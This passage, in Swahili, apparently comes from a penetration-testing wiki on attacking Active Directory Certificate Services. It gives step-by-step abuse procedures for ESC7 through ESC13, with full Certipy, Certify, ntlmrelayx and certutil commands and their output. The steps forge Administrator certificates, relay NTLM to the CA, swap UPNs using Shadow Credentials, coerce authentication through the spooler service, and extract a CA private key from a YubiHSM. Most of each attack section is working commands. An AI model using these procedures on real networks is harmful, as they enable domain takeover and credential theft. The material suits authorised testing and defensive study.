Mbinu hii inategemea ukweli kwamba watumiaji walio na haki za ufikiaji za `Manage CA` _na_ `Manage Certificates` wanaweza **kutoa vyeti kwa maombi yaliyokataliwa**. Kiolezo cha cheti cha **`SubCA`** **kinaweza kushambuliwa kwa ESC1**, lakini **wasimamizi pekee** ndio wanaoweza kujiandikisha kwa kutumia kiolezo hicho. Kwa hivyo, **mtumiaji** anaweza **kuomba** kujiandikisha kwenye **`SubCA`**—jambo ambalo **litakataliwa**—lakini **baadaye msimamizi ataliidhinisha na kulitoa**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Matumizi Mabaya

Unaweza **kujipa mwenyewe haki ya ufikiaji ya `Manage Certificates`** kwa kuongeza mtumiaji wako kama afisa mpya.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Kiolezo cha **`SubCA`** kinaweza **kuwezeshwa kwenye CA** kwa kutumia kigezo cha `-enable-template`. Kwa chaguomsingi, kiolezo cha `SubCA` kimewezeshwa.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Ikiwa tumetimiza masharti ya awali ya shambulio hili, tunaweza kuanza kwa **kuomba cheti kulingana na kiolezo cha `SubCA`**.

**Ombi hili litakataliwa**, lakini tutahifadhi ufunguo binafsi na kuandika kitambulisho cha ombi.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Kwa **`Manage CA` na `Manage Certificates`** zetu, tunaweza kisha **kuidhinisha ombi la cheti lililokataliwa** kwa amri ya `ca` na kigezo cha `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Na mwisho, tunaweza **kupata cheti kilichotolewa** kwa amri ya `req` na kigezo cha `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Shambulio la 3 – Matumizi Mabaya ya Kiendelezi cha Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Maelezo

Mbali na matumizi mabaya ya kawaida ya ESC7 (kuwezesha sifa za EDITF au kuidhinisha maombi yanayosubiri), **Certify 2.0** ilifichua mbinu mpya kabisa inayohitaji tu jukumu la *Manage Certificates* (pia huitwa **Certificate Manager / Officer**) kwenye Enterprise CA.<sup>[[3]](#references)</sup>

Mbinu ya RPC ya `ICertAdmin::SetExtension` inaweza kutekelezwa na mkuu yeyote mwenye ruhusa ya *Manage Certificates*.  Ingawa mbinu hii ilitumiwa kimapokeo na mamlaka halali za vyeti kusasisha viendelezi kwenye maombi **yanayosubiri** , mshambulizi anaweza kuitumia vibaya **kuongeza kiendelezi cha cheti kisicho chaguomsingi** (kwa mfano, OID maalum ya Sera ya Utoaji Cheti kama `1.1.1.1`) kwenye ombi linalosubiri kuidhinishwa.

Kwa kuwa kiolezo lengwa **hakifafanui thamani chaguomsingi ya kiendelezi hicho**, CA HAITAANDIKA JUU ya thamani inayodhibitiwa na mshambuliaji ombi litakapotolewa hatimaye. Kwa hiyo, cheti kitakachotokana na ombi hilo kitakuwa na kiendelezi kilichochaguliwa na mshambuliaji ambacho kinaweza:

* Kutimiza masharti ya Sera ya Programu / Utoaji ya violezo vingine vilivyo katika hatari (na kusababisha kupandishwa kwa haki).
* Kuingiza EKU au sera za ziada zinazoipa cheti uaminifu usiotarajiwa katika mifumo ya wahusika wengine.

Kwa kifupi, *Manage Certificates* – ambayo hapo awali ilichukuliwa kuwa sehemu “isiyo na uwezo mkubwa” ya ESC7 – sasa inaweza kutumiwa vibaya kwa ajili ya kupandishwa kwa haki kamili au kudumisha ufikiaji kwa muda mrefu, bila kugusa usanidi wa CA au kuhitaji ruhusa yenye vizuizi zaidi ya *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Kutumia vibaya mbinu hii kwa Certify 2.0

1. **Tuma ombi la cheti litakalobaki *likisubiri*.** Hili linaweza kulazimishwa kwa kutumia kiolezo kinachohitaji idhini ya msimamizi:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Ongeza kiendelezi maalum kwenye ombi linalosubiri** kwa kutumia amri mpya ya `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Ikiwa kiolezo hakifafanui tayari kiendelezi cha Sera za Utoaji Cheti, thamani iliyo hapo juu itabaki baada ya cheti kutolewa.

3. **Toa cheti cha ombi** (ikiwa jukumu lako pia lina haki za kuidhinisha kupitia *Manage Certificates* ) au subiri opereta alidhinishe. Baada ya kutolewa, pakua cheti:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Cheti kitakachotokana na ombi hilo sasa kina OID ya sera hasidi ya utoaji na kinaweza kutumiwa katika mashambulio yanayofuata (kwa mfano, ESC13, kupandishwa kwa haki katika kikoa, n.k.).

> KUMBUKA: Shambulio hili hili linaweza kutekelezwa kwa Certipy ≥ 4.7 kupitia amri ya `ca` na kigezo cha `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Uelekezaji Upya wa NTLM kwa Vituo vya HTTP vya AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Maelezo

> [!TIP]
> Katika mazingira ambamo **AD CS imesakinishwa**, ikiwa kuna **kituo cha uandikishaji wa wavuti kilicho hatarini** na angalau **kiolezo kimoja cha cheti kimechapishwa** kinachoruhusu **kompyuta za kikoa kujisajili na kutumia uthibitishaji wa mteja** (kama vile kiolezo chaguomsingi cha **`Machine`** ), inawezekana **mshambulizi kuhatarisha kompyuta yoyote ambayo huduma ya spooler imewashwa**!

AD CS inasaidia mbinu kadhaa za usajili zinazotumia **HTTP** , zinazopatikana kupitia majukumu ya ziada ya seva ambayo wasimamizi wanaweza kusakinisha. Violesura hivi vya usajili wa vyeti vinavyotumia HTTP vinaweza kuathiriwa na **mashambulizi ya NTLM relay**. Mshambulizi aliye kwenye **mashine iliyoathiriwa anaweza kujifanya kuwa akaunti yoyote ya AD inayothibitisha utambulisho kupitia NTLM inayoingia**. Akiwa anajifanya kuwa akaunti ya mwathiriwa, mshambulizi anaweza kufikia violesura hivi vya wavuti ili **kuomba cheti cha uthibitishaji wa mteja kwa kutumia violezo vya cheti vya `User` au `Machine`**.

- **Kiolesura cha usajili wa wavuti** (programu ya zamani ya ASP inayopatikana kwenye `http://<caserver>/certsrv/`), kwa chaguomsingi hutumia HTTP pekee, ambayo haitoi ulinzi dhidi ya mashambulizi ya NTLM relay. Aidha, huruhusu waziwazi uthibitishaji wa NTLM pekee kupitia kichwa chake cha HTTP cha Authorization, hivyo kufanya mbinu salama zaidi za uthibitishaji kama Kerberos zisitumike.
- **Huduma ya Usajili wa Vyeti** (CES), **Huduma ya Wavuti ya Sera ya Usajili wa Vyeti** (CEP), na **Huduma ya Usajili wa Vifaa vya Mtandao** (NDES) kwa chaguomsingi zinaauni uthibitishaji wa negotiate kupitia kichwa chao cha HTTP cha Authorization. Uthibitishaji wa negotiate **unaunga mkono Kerberos na** **NTLM**, na kumwezesha mshambulizi **kushusha kiwango hadi uthibitishaji wa NTLM** wakati wa mashambulizi ya relay. Ingawa huduma hizi za wavuti huwezesha HTTPS kwa chaguomsingi, HTTPS pekee **hailindi dhidi ya mashambulizi ya NTLM relay**. Ulinzi dhidi ya mashambulizi ya NTLM relay kwa huduma za HTTPS unawezekana tu HTTPS inapounganishwa na uunganishaji wa chaneli. Kwa bahati mbaya, AD CS haiwashi Extended Protection for Authentication kwenye IIS, ambayo inahitajika kwa uunganishaji wa chaneli.<sup>[[6]](#references)</sup>

**Tatizo** la kawaida la mashambulizi ya NTLM relay ni **muda mfupi wa vipindi vya NTLM** na kutoweza kwa mshambulizi kuingiliana na huduma ambazo **zinahitaji utiaji saini wa NTLM**.

Hata hivyo, kizuizi hiki kinaweza kuondolewa kwa kutumia shambulio la NTLM relay kupata cheti cha mtumiaji, kwa kuwa kipindi hudumu kulingana na muda wa uhalali wa cheti, na cheti hicho kinaweza kutumiwa na huduma ambazo **zinahitaji utiaji saini wa NTLM**. Kwa maelekezo ya kutumia cheti kilichoibwa, rejelea:


{{#ref}}
account-persistence.md
{{#endref}}

Kizuizi kingine cha mashambulizi ya NTLM relay ni kwamba **mashine inayodhibitiwa na mshambulizi lazima ithibitishiwe utambulisho na akaunti ya mwathiriwa**. Mshambulizi anaweza kusubiri au kujaribu **kulazimisha** uthibitishaji huu:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Matumizi mabaya**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` huhesabu **vituo vya mwisho vya HTTP vya AD CS vilivyowezeshwa**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Sifa ya `msPKI-Enrollment-Servers` hutumiwa na Mamlaka za Vyeti (CA) za biashara kuhifadhi vituo vya mwisho vya Huduma ya Usajili wa Vyeti (CES). Vituo hivi vya mwisho vinaweza kuchanganuliwa na kuorodheshwa kwa kutumia zana ya **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Matumizi mabaya kwa kutumia Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Matumizi mabaya kwa kutumia [Certipy](https://github.com/ly4k/Certipy)

Kwa chaguomsingi, Certipy huomba cheti kwa kutumia kiolezo cha `Machine` au `User`, kutegemea kama jina la akaunti inayotumiwa kwenye relay linaishia kwa `$`. Kiolezo mbadala kinaweza kubainishwa kwa kutumia kigezo cha `-template`.

Mbinu kama [PetitPotam](https://github.com/ly4k/PetitPotam) inaweza kutumiwa kulazimisha uthibitishaji. Unaposhughulika na vidhibiti vya kikoa, ni lazima kubainisha `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Kiendelezi cha Usalama Hakipo - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Maelezo

Thamani ya **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) ya **`msPKI-Enrollment-Flag`**, inayojulikana kama ESC9, huondoa kiendelezi cha SID `szOID_NTDS_CA_SECURITY_EXT` kwenye cheti. Mifano ya zamani ya ESC9 hutegemea tabia ya uoanifu wa KDC (`StrongCertificateBindingEnforcement=1`) au njia tofauti ya upangaji dhaifu ya Schannel. Thamani ya `1` ni **mpangilio wa kihistoria wa uoanifu**, si chaguo-msingi la sasa: Microsoft inasema ubatilishaji wa KDC ulikoma kuungwa mkono baada ya sasisho la usalama la Windows la Septemba 9, 2025. Kagua sasisho halisi la lengwa na kituo cha mwisho cha uthibitishaji kabla ya kutumia utaratibu wa zamani.<sup>[[7]](#references)</sup> Tazama [Mwongozo wa Microsoft kuhusu utekelezaji](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Masharti ambayo mpangilio wa alama hii huwa muhimu ni pamoja na:

- Kwenye KDC ya zamani inayooana, sera inayotumika ya kuunganisha cheti huruhusu upangaji; au, kituo cha mwisho cha Schannel huwezesha kando upangaji wa UPN kupitia biti `0x4` ya `CertificateMappingMethods`.
- Cheti kimewekewa alama ya `CT_FLAG_NO_SECURITY_EXTENSION` ndani ya mpangilio wa `msPKI-Enrollment-Flag`.
- Cheti kinabainisha EKU yoyote ya uthibitishaji wa mteja.
- Ruhusa za `GenericWrite` zinapatikana kwenye akaunti yoyote ili kuathiri akaunti nyingine.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Mfano wa Matumizi Mabaya

Tuseme `John@corp.local` ana ruhusa za `GenericWrite` kwenye `Jane@corp.local`, kwa lengo la kuathiri `Administrator@corp.local`. Kiolezo cha cheti cha `ESC9`, ambacho `Jane@corp.local` anaruhusiwa kujiandikisha nacho, kimesanidiwa kwa alama ya `CT_FLAG_NO_SECURITY_EXTENSION` katika mpangilio wake wa `msPKI-Enrollment-Flag`.

Kwanza, heshi ya `Jane` hupatikana kwa kutumia Shadow Credentials, kutokana na ruhusa ya `John` ya `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Kisha, `userPrincipalName` ya `Jane` hubadilishwa kuwa `Administrator`, huku sehemu ya kikoa ya `@corp.local` ikiachwa kimakusudi:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Mabadiliko haya hayakiuki vikwazo, kwa kuwa `Administrator@corp.local` hubaki tofauti na `Administrator` katika `userPrincipalName` yake.

Baada ya hapo, kiolezo cha cheti cha `ESC9`, kilichotambuliwa kuwa hatarishi, huombwa kwa niaba ya `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Inabainika kuwa `userPrincipalName` ya cheti inaonyesha `Administrator`, bila “object SID” yoyote.

Kisha `userPrincipalName` ya `Jane` hurudishwa kwenye thamani yake ya awali, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Kujaribu kuthibitisha utambulisho kwa kutumia cheti kilichotolewa sasa hutoa heshi ya NT ya `Administrator@corp.local`. Amri lazima ijumuishe `-domain <domain>` kwa sababu cheti hakibainishi kikoa:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Upangaji Dhaifu wa Vyeti - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Maelezo

Sera mbili tofauti za upangaji wa vyeti hujadiliwa mara nyingi chini ya ESC10. Soma mpangilio kwenye kituo cha mwisho kinachoshughulikia uthibitishaji husika:

- `CertificateMappingMethods` ya Schannel chini ya `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` hudhibiti upangaji wa vyeti vya mteja wa TLS kwenye seva ya programu. Biti ya UPN ni `0x4`; chaguo-msingi ni `0x18` (`0x8 | 0x10`) kwenye mifumo iliyosasishwa.
- KDC `StrongCertificateBindingEnforcement` chini ya `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` kihistoria ilidhibiti uoanifu wa uhusishaji wa cheti cha Kerberos. Thamani ya `1` si chaguomsingi ya sasa inayotegemeka, na Microsoft ilisitisha usaidizi wa ubatilishaji huu kupitia sasisho la usalama la Windows la Septemba 9, 2025. Hali yake peke yake haielezi upangaji wa UPN wa Schannel.<sup>[[7]](#references)</sup>

**Kesi ya 1**

Kihistoria, wakati KDC ya zamani ilipoheshimu `StrongCertificateBindingEnforcement=0`; thibitisha kiwango cha masasisho kwa sababu ubatilishaji huu hautumiki tena kwenye mifumo ya sasa iliyosakinishiwa viraka.

**Kesi ya 2**

Wakati biti ya UPN ya `CertificateMappingMethods` (`0x4`) imewashwa kwenye kituo cha mwisho cha cheti cha mteja cha Schannel. Hii ni mipangilio tofauti na utekelezaji wa uhusishaji thabiti wa KDC, na bado inahitaji cheti cha uthibitishaji wa mteja kinachoweza kusajiliwa pamoja na udhibiti unaotumika wa sifa ya akaunti iliyopangiwa.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Kesi ya Matumizi Mabaya ya 1

Katika uwekaji wa zamani ambapo KDC bado inaheshimu `StrongCertificateBindingEnforcement=0`, udhibiti wa `userPrincipalName` ya akaunti unaweza kuwa sehemu ya njia ya upangaji dhaifu kuelekea akaunti nyingine. Usajili wa cheti unaohitajika, upangaji, utambulisho lengwa na uthibitishaji uliofanikiwa lazima vikaguliwe kando; ACE ya `GenericWrite` au thamani ya sajili pekee haithibitishi kutwaa akaunti.

Kwa mfano, akiwa na ruhusa za `GenericWrite` kwenye `Jane@corp.local`, mshambuliaji hulenga kuhujumu `Administrator@corp.local`. Utaratibu huu unaakisi ESC9, na kuruhusu kutumiwa kwa kiolezo chochote cha cheti.

Kwanza, heshi ya `Jane` hupatikana kwa kutumia Shadow Credentials, kwa kutumia vibaya `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Kisha, `userPrincipalName` ya `Jane` hubadilishwa kuwa `Administrator`, kwa kuacha kimakusudi sehemu ya `@corp.local` ili kuepuka ukiukaji wa kizuizi.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Baada ya hapo, cheti kinachowezesha uthibitishaji wa mteja huombwa kama `Jane`, kwa kutumia kiolezo chaguomsingi cha `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Kisha `userPrincipalName` ya `Jane` hurejeshwa kwenye thamani yake ya awali, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Kuthibitisha utambulisho kwa cheti kilichopatikana kutatoa heshi ya NT ya `Administrator@corp.local`; ni lazima kubainisha kikoa kwenye amri kwa sababu cheti hakina maelezo ya kikoa.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Kesi ya Matumizi Mabaya ya 2

Ikiwa `CertificateMappingMethods` ina alama ya biti ya `UPN` (`0x4`), akaunti A yenye ruhusa za `GenericWrite` inaweza kuhujumu akaunti yoyote B isiyo na sifa ya `userPrincipalName`, ikiwemo akaunti za mashine na msimamizi wa kikoa aliyejengewa ndani, `Administrator`.

Hapa, lengo ni kuhujumu `DC$@corp.local`, tukianza kwa kupata heshi ya `Jane` kupitia Shadow Credentials, kwa kutumia `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Kisha `userPrincipalName` ya `Jane` huwekwa kuwa `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Cheti cha uthibitishaji wa mteja huombwa kama `Jane` kwa kutumia kiolezo chaguomsingi cha `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Baada ya mchakato huu, `userPrincipalName` ya `Jane` hurejeshwa kwenye thamani yake ya awali.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Ili kuthibitisha utambulisho kupitia Schannel, chaguo la `-ldap-shell` la Certipy hutumiwa, na kuonyesha kuwa uthibitishaji umefanikiwa kama `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Kupitia ganda la LDAP, amri kama vile `set_rbcd` huwezesha mashambulizi ya Resource-Based Constrained Delegation (RBCD), ambayo yanaweza kuhujumu kidhibiti kikoa.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Athari hii pia inahusu akaunti yoyote ya mtumiaji isiyo na `userPrincipalName` au ambapo hailingani na `sAMAccountName`. Akaunti chaguomsingi ya `Administrator@corp.local` ni shabaha kuu kutokana na mamlaka yake ya juu ya LDAP na kutokuwepo kwa `userPrincipalName` kwa chaguomsingi.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Kuelekeza NTLM kwa ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Maelezo

Ikiwa Seva ya CA haijasanidiwa kwa `IF_ENFORCEENCRYPTICERTREQUEST`, mashambulizi ya relay ya NTLM yanaweza kufanywa bila kusaini kupitia huduma ya RPC. [Marejeo yako hapa](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Unaweza kutumia `certipy` kubaini ikiwa `Enforce Encryption for Requests` imezimwa; certipy itaonyesha udhaifu wa `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Hali ya matumizi mabaya

Unahitaji kusanidi seva ya relay:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Kumbuka: Kwa vidhibiti vya kikoa, lazima tubainishe `-template` katika DomainController.

Au tumia [fork ya impacket ya sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Ufikiaji wa Shell kwenye CA ya ADCS kwa YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Maelezo

Wasimamizi wanaweza kusanidi Mamlaka ya Cheti ili ihifadhiwe kwenye kifaa cha nje kama vile "Yubico YubiHSM2".

Ikiwa kifaa cha USB kimeunganishwa kwenye seva ya CA kupitia mlango wa USB, au kupitia seva ya vifaa vya USB iwapo seva ya CA ni mashine pepe, Kihifadhi Funguo huhitaji ufunguo wa uthibitishaji (ambao wakati mwingine huitwa "nenosiri") ili kuunda na kutumia funguo katika YubiHSM.

Ufunguo/nenosiri hili huhifadhiwa kwenye sajili kama maandishi wazi chini ya `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Marejeo yako [hapa](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Hali ya matumizi mabaya

Ikiwa ufunguo binafsi wa CA umehifadhiwa kwenye kifaa halisi cha USB unapopata ufikiaji wa shell, inawezekana kuupata tena.

Kwanza, unahitaji kupata cheti cha CA (hiki ni cha umma), kisha:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Hatimaye, tumia amri ya certutil `-sign` kutengeneza cheti kipya chochote kwa kutumia cheti cha CA na ufunguo wake binafsi.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Matumizi Mabaya ya Kiungo cha Kikundi cha OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Maelezo

Sifa ya `msPKI-Certificate-Policy` huruhusu sera ya utoaji kuongezwa kwenye kiolezo cha cheti. Vitu vya `msPKI-Enterprise-Oid`, vinavyohusika na utoaji wa sera, vinaweza kugunduliwa katika Muktadha wa Kutaja wa Usanidi (CN=OID,CN=Public Key Services,CN=Services) wa kontena la PKI OID. Sera inaweza kuunganishwa na kikundi cha AD kwa kutumia sifa ya `msDS-OIDToGroupLink` ya kitu hiki, na hivyo kuwezesha mfumo kumuidhinisha mtumiaji anayewasilisha cheti kana kwamba ni mwanachama wa kikundi hicho. [Marejeo yako hapa](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Kwa maneno mengine, mtumiaji anapokuwa na ruhusa ya kujiandikisha kupata cheti na cheti hicho kimeunganishwa na kundi la OID, mtumiaji anaweza kurithi haki za kundi hilo.

Tumia [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) kupata OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Hali ya Matumizi Mabaya

Ili kupata ruhusa za mtumiaji, unaweza kutumia `certipy find` au `Certify.exe find /showAllPermissions`.

Ikiwa `John` ana ruhusa ya kujiandikisha kwa kutumia `VulnerableTemplate`, mtumiaji anaweza kurithi haki za kundi la `VulnerableGroup`.

Anachohitaji kufanya ni kubainisha kiolezo tu; atapata cheti chenye haki za OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Matumizi Mabaya ya Ulinganishaji Dhahiri wa Cheti — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Maelezo

Maelezo katika https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping yana maelezo ya kina sana. Hapa chini kuna nukuu ya maandishi asilia.<sup>[[14]](#references)</sup>

